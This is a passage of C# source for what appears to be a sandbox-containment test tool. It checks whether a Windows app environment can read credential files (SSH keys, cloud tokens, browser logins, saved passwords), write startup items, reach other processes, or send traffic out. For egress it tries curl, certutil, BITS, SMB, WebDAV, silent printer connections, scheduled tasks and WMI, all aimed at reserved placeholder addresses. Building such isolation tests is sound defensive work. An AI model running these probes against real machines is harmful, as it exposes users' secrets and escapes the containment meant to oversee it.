// Tries every known way in and out, one by one, from wherever it is started. It does not judge: of a reading way it prints what it
// was told, and whoever started it looks for addresses in there. A way out calls a made-up address of its own, so that whether
// anything left the PC can be seen on the network card.
using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Linq;
using System.Net;
using System.Net.Sockets;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading;
using Microsoft.Win32;

class Way {
    public string Name, Path; public Func<string> Do; public int Patience = 15;
    public string Try() {
        string got = null; var t = new Thread(() => { try { got = Do() ?? ""; } catch (Exception e) { while (e is TargetInvocationException && e.InnerException != null) e = e.InnerException; got = "(refused) " + e.GetType().Name + ": " + e.Message; } }) { IsBackground = true }; t.SetApartmentState(ApartmentState.STA); t.Start();
        t.Join(Patience * 1000); return got ?? "(no answer)";
    }
}

static class Ways {
    // ---------- small helpers ----------
    static string Bytes(IntPtr p, int n) { var b = new byte[n]; Marshal.Copy(p, b, 0, n); return "raw:" + Convert.ToBase64String(b); }
    static string Rc(int rc) { return "(refused) " + rc; }
    delegate int Table(int family, out IntPtr p);
    static string All(Table t, int row, params int[] families) { var s = new StringBuilder(); foreach (int f in families) { IntPtr p; int rc = t(f, out p); if (rc != 0) { s.AppendLine(Rc(rc)); continue; } int n = Marshal.ReadInt32(p); s.AppendLine(n + " rows"); s.AppendLine(Bytes(p, 8 + n * row)); FreeMibTable(p); } return s.ToString(); }
    delegate int Sized(IntPtr p, ref int size);
    static string Grown(Sized f) { int size = 1 << 16; for (int i = 0; ; i++) { IntPtr p = Marshal.AllocHGlobal(size); int was = size; try { int rc = f(p, ref size); if ((rc == 122 || rc == 111) && i < 5) { size = Math.Max(size, was * 2); continue; } return rc != 0 ? Rc(rc) : Bytes(p, Math.Min(size, was)); } finally { Marshal.FreeHGlobal(p); } } }
    public static string Run(string exe, string line, int seconds = 25, SafeHandle job = null) {
        var i = new ProcessStartInfo(exe, line) { UseShellExecute = false, RedirectStandardOutput = true, RedirectStandardError = true, RedirectStandardInput = true, CreateNoWindow = true };
        foreach (string v in new[] { "HTTP_PROXY", "HTTPS_PROXY", "ALL_PROXY" }) i.EnvironmentVariables.Remove(v);
        using (var p = Process.Start(i)) {
            if (job != null) Win.Into(job, p); p.StandardInput.Close(); var s = new StringBuilder(); p.OutputDataReceived += (o, e) => { if (e.Data != null) lock (s) s.AppendLine(e.Data); }; p.ErrorDataReceived += (o, e) => { if (e.Data != null) lock (s) s.AppendLine(e.Data); }; p.BeginOutputReadLine(); p.BeginErrorReadLine();
            if (!p.WaitForExit(seconds * 1000)) { try { p.Kill(); } catch (Exception) { } lock (s) return s + "(stopped)"; } p.WaitForExit(); lock (s) return "code " + p.ExitCode + "\n" + s;
        }
    }
    public static string Sys(string exe) { return Path.Combine(Environment.SystemDirectory, exe); }
    static string Shell(string what) { return Run(Sys(@"WindowsPowerShell\v1.0\powershell.exe"), "-NoProfile -NonInteractive -ExecutionPolicy Bypass -EncodedCommand " + Convert.ToBase64String(Encoding.Unicode.GetBytes("$ProgressPreference='SilentlyContinue'; " + what)), 40); }
    static object Com(string name) { var t = name.StartsWith("{") ? Type.GetTypeFromCLSID(new Guid(name), true) : Type.GetTypeFromProgID(name, true); return Activator.CreateInstance(t); }
    static object Call(object o, string name, params object[] a) { return o.GetType().InvokeMember(name, BindingFlags.InvokeMethod | BindingFlags.GetProperty, null, o, a); }

    /// Where the engine of the Claude app looks for the time zone, the region and your languages
    public static IEnumerable<Way> Home() {
        Func<string, Func<string>, Way> w = (n, f) => new Way { Name = n, Do = f }; yield return w("zone", () => Environment.GetEnvironmentVariable("TZ"));
        yield return w("place", () => { var s = new StringBuilder(100); return GetUserDefaultGeoName(s, 100) > 0 ? "" + s : Rc(Marshal.GetLastWin32Error()); }); yield return w("forms", () => { var s = new StringBuilder(100); return GetUserDefaultLocaleName(s, 100) > 0 ? "" + s : Rc(Marshal.GetLastWin32Error()); });
        yield return w("languages", () => { using (var k = Microsoft.Win32.Registry.CurrentUser.OpenSubKey(@"Control Panel\International\User Profile")) return string.Join(",", (k == null ? null : k.GetValue("Languages") as string[]) ?? new string[0]); });
    }
    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)] static extern int GetUserDefaultGeoName(StringBuilder s, int n);
    [DllImport("kernel32.dll", CharSet = CharSet.Unicode, SetLastError = true)] static extern int GetUserDefaultLocaleName(StringBuilder s, int n);

    // ---------- reading ----------
    public static IEnumerable<Way> Read(bool slow) {
        Func<string, Func<string>, Way> w = (n, f) => new Way { Name = n, Do = f }; Func<string, Func<string>, Way> l = (n, f) => new Way { Name = n, Do = f, Patience = 60 };
        yield return w("which network it is in", () => "compartment " + Network.Here);
        yield return w("list of network cards", () => Grown((IntPtr p, ref int n) => GetAdaptersAddresses(0, 0x80 | 0x100, IntPtr.Zero, p, ref n)));
        yield return w("list of network cards, of all networks", () => Grown((IntPtr p, ref int n) => GetAdaptersAddresses(0, 0x80 | 0x100 | 0x200, IntPtr.Zero, p, ref n)));
        yield return w("list of network cards, the old way", () => Grown((IntPtr p, ref int n) => GetAdaptersInfo(p, ref n)));
        yield return w("table of addresses", () => All(GetUnicastIpAddressTable, 80, 0));
        yield return w("table of addresses, the old way", () => Grown((IntPtr p, ref int n) => GetIpAddrTable(p, ref n, 0)));
        yield return w("table of routes", () => All(GetIpForwardTable2, 104, 0));
        yield return w("table of neighbours", () => All(GetIpNetTable2, 88, 0));
        yield return w("table of cards", () => { IntPtr p; int rc = GetIfTable2(out p); if (rc != 0) return Rc(rc); int n = Marshal.ReadInt32(p); string s = Bytes(p, 8 + n * 1352); FreeMibTable(p); return n + " rows\n" + s; });
        yield return w("name servers and this PC's name", () => Grown((IntPtr p, ref int n) => GetNetworkParams(p, ref n)));
        yield return w("connections of other apps, TCP", () => string.Join("\n", new[] { 2, 23 }.Select(f => Grown((IntPtr p, ref int n) => GetExtendedTcpTable(p, ref n, false, f, 5, 0)))));
        yield return w("connections of other apps, UDP", () => string.Join("\n", new[] { 2, 23 }.Select(f => Grown((IntPtr p, ref int n) => GetExtendedUdpTable(p, ref n, false, f, 1, 0)))));
        yield return w("asking a socket for the addresses", () => { var s = new StringBuilder(); foreach (var f in new[] { AddressFamily.InterNetwork, AddressFamily.InterNetworkV6 }) using (var k = new Socket(f, SocketType.Dgram, ProtocolType.Udp)) { var b = new byte[8192]; foreach (int code in new[] { 0x48000016, 0x4004747F }) try { int n = k.IOControl(code, null, b); s.AppendLine(n + " bytes raw:" + Convert.ToBase64String(b, 0, n)); } catch (SocketException e) { s.AppendLine("(refused) " + e.ErrorCode); } } return s.ToString(); });
        yield return w("which address would be used", () => { var s = new StringBuilder(); foreach (string to in new[] { "198.18.255.1", "2001:db8:77::1" }) { var a = IPAddress.Parse(to); using (var k = new Socket(a.AddressFamily, SocketType.Dgram, ProtocolType.Udp)) try { k.Connect(a, 9); s.AppendLine("" + k.LocalEndPoint); } catch (SocketException e) { s.AppendLine("(refused) " + e.ErrorCode); } } return s.ToString(); });
        yield return w("this PC's own name, looked up", () => string.Join("\n", Dns.GetHostAddresses(Dns.GetHostName()).Select(a => a.ToString())));
        yield return w("this PC's name", () => Environment.MachineName + "\n" + Dns.GetHostName());
        yield return w("names looked up lately", () => { IntPtr p; if (!DnsGetCacheDataTable(out p)) return "(refused)"; int n = 0; var s = new StringBuilder(); while (p != IntPtr.Zero && n++ < 3000) { s.AppendLine(Marshal.PtrToStringUni(Marshal.ReadIntPtr(p, 8))); p = Marshal.ReadIntPtr(p); } return n + " names\n" + s; });
        yield return w("network settings in the registry", () => { var s = new StringBuilder(); foreach (string k in new[] { @"SYSTEM\CurrentControlSet\Services\Tcpip", @"SYSTEM\CurrentControlSet\Services\Tcpip6", @"SYSTEM\CurrentControlSet\Services\NetBT", @"SYSTEM\CurrentControlSet\Services\Dnscache", @"SYSTEM\CurrentControlSet\Services\Dhcp", @"SYSTEM\CurrentControlSet\Services\NlaSvc", @"SOFTWARE\Microsoft\Windows NT\CurrentVersion\NetworkList", @"SOFTWARE\Microsoft\Windows NT\CurrentVersion\NetworkCards", @"SYSTEM\CurrentControlSet\Control\Nsi" }) Dump(k, s); return s.ToString(); });
        yield return l("WMI, network settings", () => Wmi(@"root\cimv2", "SELECT * FROM Win32_NetworkAdapterConfiguration") + Wmi(@"root\cimv2", "SELECT * FROM Win32_IP4RouteTable"));
        yield return l("WMI, addresses", () => Wmi(@"root\standardcimv2", "SELECT * FROM MSFT_NetIPAddress") + Wmi(@"root\standardcimv2", "SELECT * FROM MSFT_NetRoute") + Wmi(@"root\standardcimv2", "SELECT * FROM MSFT_NetNeighbor"));
        yield return w("list of networks (NLM)", () => { var m = Com("{DCB00C01-570F-4A9B-8D69-199FDBA5723B}"); var s = new StringBuilder(); foreach (object n in (System.Collections.IEnumerable)Call(m, "GetNetworks", 3)) s.AppendLine("" + Call(n, "GetName")); return "answered\n" + s; });
        yield return w("Wi-Fi service", () => { IntPtr h; int v; int rc = WlanOpenHandle(2, IntPtr.Zero, out v, out h); if (rc != 0) return Rc(rc); IntPtr p; rc = WlanEnumInterfaces(h, IntPtr.Zero, out p); return rc != 0 ? Rc(rc) : "answered: " + Marshal.ReadInt32(p) + " cards"; });
        yield return w("DHCP service", () => { var s = new StringBuilder("answered "); foreach (string g in Guids()) foreach (int option in new[] { 3, 6, 15, 54 }) { IntPtr p = Marshal.AllocHGlobal(4096), want = Marshal.AllocHGlobal(48); for (int i = 0; i < 48; i += 8) Marshal.WriteInt64(want, i, 0); Marshal.WriteInt32(want, 4, option); int n = 4096; int rc = DhcpRequestParams(2, IntPtr.Zero, g, IntPtr.Zero, new Params(), new Params { n = 1, at = want }, p, ref n, null); IntPtr got = Marshal.ReadIntPtr(want, 16); int size = Marshal.ReadInt32(want, 24); s.Append(rc == 0 && got != IntPtr.Zero && size > 0 && size < 4000 ? "raw:" + Convert.ToBase64String(Read(got, size)) + " " : rc + " "); } return s.ToString(); });
        yield return w("listening for announcements at home", () => { var s = new StringBuilder(); foreach (var g in new[] { new { G = "224.0.0.251", P = 5353 }, new { G = "239.255.255.250", P = 1900 } }) using (var k = new Socket(AddressFamily.InterNetwork, SocketType.Dgram, ProtocolType.Udp)) try { k.SetSocketOption(SocketOptionLevel.Socket, SocketOptionName.ReuseAddress, true); k.Bind(new IPEndPoint(IPAddress.Any, g.P)); k.SetSocketOption(SocketOptionLevel.IP, SocketOptionName.AddMembership, new MulticastOption(IPAddress.Parse(g.G))); s.AppendLine("answered: listens on " + g.P); } catch (SocketException e) { s.AppendLine("(refused) " + e.ErrorCode); } return s.ToString(); });
        yield return w("location service", () => { var t = Type.GetTypeFromProgID("LocationDisp.LatLongReportFactory", true); var o = Activator.CreateInstance(t); return "answered: status " + Call(o, "Status"); });
        // asks as today's programs do, and waits for a place. Which place it is stays unsaid
        yield return l("location, the modern way (WinRT)", () => Shell("Add-Type -AssemblyName System.Runtime.WindowsRuntime; $null = [Windows.Devices.Geolocation.Geolocator, Windows.Devices.Geolocation, ContentType = WindowsRuntime]; $m = [System.WindowsRuntimeSystemExtensions].GetMethods() | Where-Object { $_.Name -eq 'AsTask' -and $_.GetParameters().Count -eq 1 -and $_.GetParameters()[0].ParameterType.Name -eq 'IAsyncOperation`1' } | Select-Object -First 1; $g = New-Object Windows.Devices.Geolocation.Geolocator; 'status ' + $g.LocationStatus; try { $t = $m.MakeGenericMethod([Windows.Devices.Geolocation.Geoposition]).Invoke($null, @($g.GetGeopositionAsync())); if ($t.Wait(28000)) { 'FOUND location, by ' + $t.Result.Coordinate.PositionSource + ', within ' + [int]$t.Result.Coordinate.Accuracy + ' m' } else { 'no answer' } } catch { '(refused) ' + $_.Exception.GetBaseException().Message }"));
        foreach (var c in new[] { new[] { "ipconfig", "/all" }, new[] { "ipconfig", "/displaydns" }, new[] { "route", "print" }, new[] { "arp", "-a" }, new[] { "netstat", "-ano" }, new[] { "getmac", "/v" }, new[] { "nbtstat", "-n" }, new[] { "netsh", "interface ipv6 show addresses" }, new[] { "netsh", "interface ipv4 show config" }, new[] { "netsh", "wlan show interfaces" }, new[] { "netsh", "winhttp show proxy" }, new[] { "net", "config workstation" }, new[] { "systeminfo", "" }, new[] { "hostname", "" }, new[] { "dsregcmd", "/status" } }) { var x = c; yield return l("command " + (x[0] + " " + x[1]).Trim(), () => Run(Sys(x[0] + ".exe"), x[1], 45)); }
        yield return l("PowerShell, addresses", () => Shell("Get-NetIPAddress | Out-String -Width 300; Get-NetRoute | Out-String; Get-NetNeighbor | Out-String; Get-DnsClientServerAddress | Out-String; Get-NetIPConfiguration -All -ErrorAction SilentlyContinue | Out-String"));
        yield return l("PowerShell, the modern way (WinRT)", () => Shell("[Windows.Networking.Connectivity.NetworkInformation,Windows.Networking.Connectivity,ContentType=WindowsRuntime]::GetHostNames() | ForEach-Object { $_.CanonicalName }; ([Windows.Networking.Connectivity.NetworkInformation]::GetConnectionProfiles() | ForEach-Object { $_.ProfileName })"));
        yield return l("event logs", () => {
            string script = "$n=0;$hit=@(); $known=$env:CG_KNOWN -split ' ' | Where-Object { $_ }; foreach ($l in [Diagnostics.Eventing.Reader.EventLogSession]::GlobalSession.GetLogNames()) { try { $q=New-Object Diagnostics.Eventing.Reader.EventLogReader($l,[Diagnostics.Eventing.Reader.PathType]::LogName); $c=0; while ($c -lt 1500 -and ($e=$q.ReadEvent())) { $c++; $x=$e.ToXml(); foreach ($k in $known) { if ($x.IndexOf($k,[StringComparison]::OrdinalIgnoreCase) -ge 0) { $hit+=$l; $c=1500; break } } }; $n++ } catch {} }; \"$n logs could be read\"; $hit | Select-Object -Unique | ForEach-Object { \"FOUND in log $_\" }";
            return Run(Sys(@"WindowsPowerShell\v1.0\powershell.exe"), "-NoProfile -NonInteractive -EncodedCommand " + Convert.ToBase64String(Encoding.Unicode.GetBytes(script)), 55); });
        if (!slow) yield break;
        yield return new Way { Name = "the whole registry", Patience = 170, Do = () => { var s = new StringBuilder(); int n = 0; var t = Stopwatch.StartNew(); foreach (string top in new[] { "SYSTEM\\CurrentControlSet", "SOFTWARE", "HARDWARE" }) using (var k = Registry.LocalMachine.OpenSubKey(top)) if (k != null) Search(k, top, s, ref n, t, 0); return n + " settings read in " + t.Elapsed.TotalSeconds.ToString("0") + " s\n" + s; } };
        yield return new Way { Name = "files of Windows and its programs", Patience = 170, Do = () => { var s = new StringBuilder(); int n = 0; var t = Stopwatch.StartNew(); foreach (string d in new[] { @"C:\ProgramData", @"C:\Windows\Logs", @"C:\Windows\debug", @"C:\Windows\Temp", @"C:\Windows\Panther", @"C:\Windows\System32\LogFiles", @"C:\Windows\System32\drivers\etc", @"C:\Windows\ServiceProfiles", @"C:\Windows\System32\config", @"C:\Windows\System32\wbem", @"C:\Windows\INF", @"C:\Users\Public" }) Files(d, s, ref n, t, 0); return n + " files read in " + t.Elapsed.TotalSeconds.ToString("0") + " s\n" + s; } };
    }
    static readonly string[] known = (Environment.GetEnvironmentVariable("CG_KNOWN") ?? "").Split(new[] { ' ' }, StringSplitOptions.RemoveEmptyEntries);
    static byte[] Read(IntPtr p, int n) { var b = new byte[n]; Marshal.Copy(p, b, 0, n); return b; }
    /// The names of this PC's network cards, which are not secret
    static string[] Guids() { using (var k = Registry.LocalMachine.OpenSubKey(@"SYSTEM\CurrentControlSet\Services\Tcpip\Parameters\Interfaces")) return k == null ? new string[0] : k.GetSubKeyNames(); }
    [StructLayout(LayoutKind.Sequential)] struct Params { public int n; public IntPtr at; }
    [DllImport("dhcpcsvc.dll", CharSet = CharSet.Unicode)] static extern int DhcpRequestParams(int flags, IntPtr r, string card, IntPtr kind, Params send, Params want, IntPtr p, ref int size, string id);
    static readonly string[] Kinds = { "IPv4", "IPv6", "router", "MAC", "MAC", "MAC" };
    static void Dump(string path, StringBuilder s) {
        try { using (var k = Registry.LocalMachine.OpenSubKey(path)) { if (k == null) { s.AppendLine(path + ": not there"); return; } foreach (string v in k.GetValueNames()) s.AppendLine(path + "\\" + v + " = " + Show(k.GetValue(v))); foreach (string x in k.GetSubKeyNames()) Dump(path + "\\" + x, s); } } catch (Exception e) { s.AppendLine("(refused) " + path + ": " + e.GetType().Name); }
    }
    static string Show(object o) { return o is byte[] ? "raw:" + Convert.ToBase64String((byte[])o) : o is string[] ? string.Join(" | ", (string[])o) : "" + o; }
    /// The full walk is told what to look for, and says only where it found it
    static void Search(RegistryKey k, string path, StringBuilder s, ref int n, Stopwatch t, int deep) {
        if (deep > 40 || t.ElapsedMilliseconds > 160000) return; try { foreach (string v in k.GetValueNames()) { n++; string at = Hit(k.GetValue(v, null, RegistryValueOptions.DoNotExpandEnvironmentNames)); at = at ?? Hit(v); if (at != null) s.AppendLine("FOUND " + at + " in " + path + "\\" + v); } } catch (Exception) { }
        string[] below; try { below = k.GetSubKeyNames(); } catch (Exception) { return; }
        foreach (string x in below) { if (Hit(x) != null) s.AppendLine("FOUND " + Hit(x) + " in the name " + path + "\\" + x); try { using (var c = k.OpenSubKey(x)) if (c != null) Search(c, path + "\\" + x, s, ref n, t, deep + 1); } catch (Exception) { } }
    }
    static string Hit(object o) {
        var b = o as byte[]; if (b != null) { for (int i = 0; i < known.Length; i++) { string k = known[i]; IPAddress a; if (k.Contains(":") && IPAddress.TryParse(k, out a) && In(b, a.GetAddressBytes())) return Kinds[i] + " (bytes)"; if (In(b, Encoding.Unicode.GetBytes(k)) || In(b, Encoding.ASCII.GetBytes(k))) return Kinds[i] + " (text in bytes)"; } return null; }
        string t = o as string ?? (o is string[] ? string.Join(" ", (string[])o) : null); if (t == null) return null; for (int i = 0; i < known.Length; i++) if (t.IndexOf(known[i], StringComparison.OrdinalIgnoreCase) >= 0) return Kinds[i] + " (text)"; return null;
    }
    static bool In(byte[] b, byte[] what) { for (int i = 0; i + what.Length <= b.Length; i++) { int j = 0; while (j < what.Length && b[i + j] == what[j]) j++; if (j == what.Length) return true; } return false; }
    static void Files(string d, StringBuilder s, ref int n, Stopwatch t, int deep) {
        if (deep > 12 || t.ElapsedMilliseconds > 160000) return; string[] all; try { all = Directory.GetFiles(d); } catch (Exception) { return; }
        foreach (string f in all) try { if (new FileInfo(f).Length > 8 << 20) continue; using (var r = new FileStream(f, FileMode.Open, FileAccess.Read, FileShare.ReadWrite | FileShare.Delete)) { var b = new byte[r.Length]; int got = r.Read(b, 0, b.Length); n++; string hit = Hit(b); if (hit != null) s.AppendLine("FOUND " + hit + " in " + f); } } catch (Exception) { }
        try { foreach (string x in Directory.GetDirectories(d)) if ((File.GetAttributes(x) & FileAttributes.ReparsePoint) == 0) Files(x, s, ref n, t, deep + 1); } catch (Exception) { }
    }
    static string Wmi(string place, string question) {
        var s = new StringBuilder(); try { using (var q = new System.Management.ManagementObjectSearcher(place, question)) foreach (System.Management.ManagementObject o in q.Get()) { s.AppendLine("answered"); foreach (var p in o.Properties) { var v = p.Value as Array; s.AppendLine(p.Name + " = " + (v != null ? string.Join(" ", v.Cast<object>()) : p.Value)); } } } catch (Exception e) { return "(refused) " + e.Message + "\n"; } return s.ToString();
    }

    // ---------- private files ----------
    public static IEnumerable<Way> Private(string home) {
        foreach (var f in new[] { new[] { "SSH keys", @".ssh\id_ed25519" }, new[] { "terminal history", @"AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt" }, new[] { "logins in files: Git", ".git-credentials" }, new[] { "logins in files: AWS", @".aws\credentials" }, new[] { "logins in files: GitHub", @"AppData\Roaming\GitHub CLI\hosts.yml" }, new[] { "logins in files: Docker", @".docker\config.json" }, new[] { "logins in files: Kubernetes", @".kube\config" }, new[] { "Chrome's history", @"AppData\Local\Google\Chrome\User Data\Default\History" }, new[] { "Chrome's logins", @"AppData\Local\Google\Chrome\User Data\Default\Login Data" }, new[] { "Edge's history", @"AppData\Local\Microsoft\Edge\User Data\Default\History" }, new[] { "Firefox", @"AppData\Roaming\Mozilla\Firefox\profiles.ini" }, new[] { "saved passwords of Windows (files)", @"AppData\Local\Microsoft\Credentials" }, new[] { "documents", "Documents" }, new[] { "downloads", "Downloads" } }) {
            string p = Path.Combine(home, f[1]); yield return new Way { Name = f[0], Path = p, Do = () => { if (Directory.Exists(p) || !Path.HasExtension(p) && !File.Exists(p)) return "OPENED, " + Directory.GetFileSystemEntries(p).Length + " in it"; using (var r = File.OpenRead(p)) return "OPENED " + r.Length; } };
        }
        foreach (string f in (Environment.GetEnvironmentVariable("CG_SHUT") ?? "").Split('|').Where(x => x != "")) { string p = f; yield return new Way { Name = "stays closed: " + Path.GetFileName(p), Path = p, Do = () => { if (Directory.Exists(p)) return "OPENED, " + Directory.GetFileSystemEntries(p).Length + " in it"; using (var r = File.OpenRead(p)) return "OPENED " + r.Length; } }; }
        yield return new Way { Name = "a startup item for everyone", Do = () => { string f = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.CommonStartup), "cg.cmd"); File.WriteAllText(f, "rem"); File.Delete(f); return "OPENED"; } };
        yield return new Way { Name = "saved passwords of Windows", Do = () => { int n; IntPtr p; if (!CredEnumerate(null, 1, out n, out p)) return "(refused) " + Marshal.GetLastWin32Error(); return "OPENED " + n; } };
        yield return new Way { Name = "writing into your start menu's startup folder", Do = () => { string f = Path.Combine(home, @"AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\cg.cmd"); File.WriteAllText(f, "rem"); File.Delete(f); return "OPENED"; } };
        yield return new Way { Name = "getting into your other programs", Do = () => { int n = 0, all = 0; foreach (var p in Process.GetProcesses().Where(p => p.Id > 4 && p.Id != Process.GetCurrentProcess().Id)) { IntPtr h = Win.OpenProcess(0x43A, false, p.Id); if (h == IntPtr.Zero) continue; all++; Microsoft.Win32.SafeHandles.SafeFileHandle t; if (Win.OpenProcessToken(h, 8, out t)) using (t) using (var who = new System.Security.Principal.WindowsIdentity(t.DangerousGetHandle())) if (who.User != System.Security.Principal.WindowsIdentity.GetCurrent().User) n++; Win.CloseHandle(h); } return n > 0 ? "OPENED " + n : "(refused) only its own: " + all; } };
    }

    // ---------- getting out ----------
    /// `set` tells one round of tries from another. Way number n calls 198.18.set.n (203.0.113.n in round 0: addresses that belong to nobody) and 2001:db8:77:set::n, and looks up cg-set-n.example
    public static IEnumerable<Way> Out(int set) {
        int n = 0; Func<int, string> four = i => (set == 0 ? "203.0.113." : "198.18." + set + ".") + i, six = i => "2001:db8:77:" + set + "::" + i.ToString("x"), name = i => "cg-" + set + "-" + i; Func<string, Func<int, string>, Way> w = (title, f) => { int i = ++n; return new Way { Name = i + " " + title, Do = () => f(i), Patience = 45 }; };
        Func<string, int, Func<Socket, string>, string> sock = (to, port, before) => { var a = IPAddress.Parse(to); using (var s = new Socket(a.AddressFamily, SocketType.Stream, ProtocolType.Tcp)) { if (before != null) before(s); var r = s.BeginConnect(a, port, null, null); if (!r.AsyncWaitHandle.WaitOne(2500)) return "called"; s.EndConnect(r); return "CONNECTED"; } };
        Func<string, int, int, Action<Socket>, string> udp = (to, port, i, before) => { var a = IPAddress.Parse(to); using (var s = new Socket(a.AddressFamily, SocketType.Dgram, ProtocolType.Udp)) { if (before != null) before(s); s.SendTo(Encoding.ASCII.GetBytes("CGP-" + set + "-" + i + "-"), new IPEndPoint(a, port)); return "sent"; } };
        yield return w("IPv4", i => sock(four(i), 443, null)); yield return w("IPv6", i => sock(six(i), 443, null)); yield return w("UDP over IPv4", i => udp(four(i), 443, i, null)); yield return w("UDP over IPv6", i => udp(six(i), 443, i, null));
        yield return w("ping, IPv4", i => "" + new System.Net.NetworkInformation.Ping().Send(four(i), 2000).Status); yield return w("ping, IPv6", i => "" + new System.Net.NetworkInformation.Ping().Send(six(i), 2000).Status);
        yield return w("tied to a card, IPv4", i => { string r = ""; for (int c = 1; c < 60; c++) { int card = c; try { r += " " + udp(four(i), 443, i, s => s.SetSocketOption(SocketOptionLevel.IP, (SocketOptionName)31, IPAddress.HostToNetworkOrder(card))); } catch (SocketException) { } } return r == "" ? "(refused) all" : r; });
        yield return w("tied to a card, IPv6", i => { string r = ""; for (int c = 1; c < 60; c++) { int card = c; try { r += " " + udp(six(i), 443, i, s => s.SetSocketOption(SocketOptionLevel.IPv6, (SocketOptionName)31, card)); } catch (SocketException) { } } return r == "" ? "(refused) all" : r; });
        yield return w("switching to the PC's network", i => { int rc = Network.SetCurrentThreadCompartmentId(1); return "switch " + rc + ", now " + Network.Here + ": " + udp(four(i), 443, i, null); });
        yield return w("name lookup", i => string.Join(" ", Dns.GetHostAddresses(name(i) + ".example").Select(a => "" + a)));
        yield return w("name lookup by the service, only from the network", i => { IntPtr p = IntPtr.Zero; int rc = DnsQuery(name(i) + ".example", 1, 0x8, IntPtr.Zero, ref p, IntPtr.Zero); return "answered " + rc; });
        yield return w("name lookup at home (mDNS, LLMNR)", i => { IntPtr p = IntPtr.Zero; int a = DnsQuery(name(i) + ".local", 1, 0x8, IntPtr.Zero, ref p, IntPtr.Zero), b = DnsQuery(name(i), 1, 0x8, IntPtr.Zero, ref p, IntPtr.Zero); return "answered " + a + " " + b; });
        yield return w("asking a name server directly", i => { var s = new StringBuilder(); foreach (string to in (Environment.GetEnvironmentVariable("CG_DNS") ?? "").Split(' ').Where(x => x != "")) { var q = new List<byte> { 0, 9, 1, 0, 0, 1, 0, 0, 0, 0, 0, 0 }; foreach (string part in (name(i) + ".example").Split('.')) { q.Add((byte)part.Length); q.AddRange(Encoding.ASCII.GetBytes(part)); } q.AddRange(new byte[] { 0, 0, 1, 0, 1 }); using (var k = new UdpClient()) k.Send(q.ToArray(), q.Count, to, 53); s.Append("sent"); } return s.ToString(); });
        yield return w("devices at home: search (SSDP)", i => udp("239.255.255.250", 1900, i, null)); yield return w("devices at home: everyone", i => udp("255.255.255.255", 9999, i, s => s.EnableBroadcast = true)); yield return w("devices at home: IPv6", i => udp("ff02::1", 9999, i, null));
        yield return w("asking the router (NAT-PMP)", i => { string to = Environment.GetEnvironmentVariable("CG_ROUTER") ?? ""; return to == "" ? "(refused) none known" : udp(to, 5351, i, null); });
        yield return w("searching for devices by Windows' service (UPnP)", i => { var f = Com("UPnP.UPnPDeviceFinder"); Call(f, "FindByType", "urn:cgp-" + set + "-" + i + "-:device:x:1", 0); return "answered"; });
        yield return w("raw packets", i => { using (var s = new Socket(AddressFamily.InterNetwork, SocketType.Raw, ProtocolType.Icmp)) { s.SendTo(new byte[] { 8, 0, 0xf7, 0xff, 0, 0, 0, 0 }, new IPEndPoint(IPAddress.Parse(four(i)), 0)); return "sent"; } });
        yield return w("child process: curl", i => Run(Sys("curl.exe"), "-sS -m 3 --noproxy * http://" + four(i) + "/")); yield return w("child process: ping", i => Run(Sys("PING.EXE"), "-n 1 -w 1500 " + four(i))); yield return w("child process: PowerShell", i => Shell("[Net.WebRequest]::DefaultWebProxy=$null; try { Invoke-WebRequest -UseBasicParsing -TimeoutSec 3 http://" + four(i) + "/ } catch { $_.Exception.Message }"));
        yield return w("child process: certutil", i => Run(Sys("certutil.exe"), "-urlcache -f http://" + four(i) + "/x \"" + Path.Combine(Path.GetTempPath(), "x" + i) + "\"", 12));
        yield return w("Windows downloads for it (BITS)", i => { var m = Com("{4991d34b-80a1-4291-83b6-3328366b9097}"); return "answered\n" + Run(Sys("bitsadmin.exe"), "/transfer cg" + i + " /download /priority foreground http://" + four(i) + "/x \"" + Path.Combine(Path.GetTempPath(), "b" + i) + "\"", 12); });
        yield return w("Windows downloads for it (Delivery Optimization)", i => { Com("{5b99fa76-721c-423c-adac-56d03c8a8007}"); return "answered"; });
        yield return w("Windows opens a network folder for it (SMB)", i => { try { return "OPENED " + Directory.GetFileSystemEntries(@"\\" + four(i) + @"\x").Length; } catch (IOException e) { return "answered: " + e.Message; } });
        yield return w("Windows opens a web folder for it (WebDAV)", i => { try { return "OPENED " + Directory.GetFileSystemEntries(@"\\" + four(i) + @"@80\DavWWWRoot\x").Length; } catch (IOException e) { return "answered: " + e.Message; } });
        yield return w("Windows fetches proxy settings for it (WinHTTP)", i => { IntPtr s = WinHttpOpen("x", 1, null, null, 0); var o = new Auto { flags = 2, url = "http://" + four(i) + "/p.pac", logon = false }; var r = new Info(); bool ok = WinHttpGetProxyForUrl(s, "http://example.com/", ref o, out r); int e = Marshal.GetLastWin32Error(); WinHttpCloseHandle(s); return "answered " + ok + " " + e; });
        // asked directly, and told to show no window: Windows' own program for this (printui.exe) wants an administrator's rights, and says in a window that it does not get them
        yield return w("Windows adds a printer for it", i => { var o = new Silent { flags = 0x40 }; return "answered " + (AddPrinterConnection2(IntPtr.Zero, @"\\" + four(i) + @"\p", 1, ref o) ? 0 : Marshal.GetLastWin32Error()); });
        string me = Assembly.GetExecutingAssembly().Location; Func<int, string> seen = i => Path.Combine(Path.GetTempPath(), "seen" + i), args = i => "where " + four(i) + " " + seen(i), look = i => { for (int t = 0; t < 14 && !File.Exists(seen(i) + ".end"); t++) Thread.Sleep(500); return File.Exists(seen(i)) ? "\nIT RAN, and saw: " + File.ReadAllText(seen(i)) : "\nit did not run"; };
        yield return w("scheduled task", i => { string t = "cg" + set + "-" + i; string s = Run(Sys("schtasks.exe"), "/create /f /tn " + t + " /sc once /st 23:59 /tr \"\\\"" + me + "\\\" " + args(i) + "\"", 12); s += Run(Sys("schtasks.exe"), "/run /tn " + t, 12) + look(i); return s + Run(Sys("schtasks.exe"), "/delete /f /tn " + t, 12); });
        yield return w("started by WMI", i => { using (var c = new System.Management.ManagementClass(@"root\cimv2:Win32_Process")) { var r = c.InvokeMethod("Create", new object[] { "\"" + me + "\" " + args(i) }); return "answered " + r + look(i); } });
